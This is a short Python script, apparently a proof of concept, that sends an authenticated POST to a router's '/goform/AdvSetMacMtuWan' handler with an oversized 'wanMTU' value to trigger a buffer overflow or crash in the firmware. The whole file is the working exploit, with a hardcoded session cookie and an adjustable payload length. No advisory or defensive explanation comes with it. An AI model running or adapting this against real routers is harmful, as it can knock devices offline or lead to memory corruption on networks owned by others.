import requests, sys
n = int(sys.argv[1]) if len(sys.argv) > 1 else 2000
h = {'Cookie': 'password=452b97084f53fd461f33687a27a21f4dpxatgb'}
try:
    r = requests.post('http://192.168.0.1/goform/AdvSetMacMtuWan',
                      data={'SET':'erger','wanMTU':'w'*n,'wans.flag':'1'},
                      headers=h, timeout=8)
    print(n, r.status_code, r.text[:200])
except Exception as e:
    print(n, type(e).__name__, e)
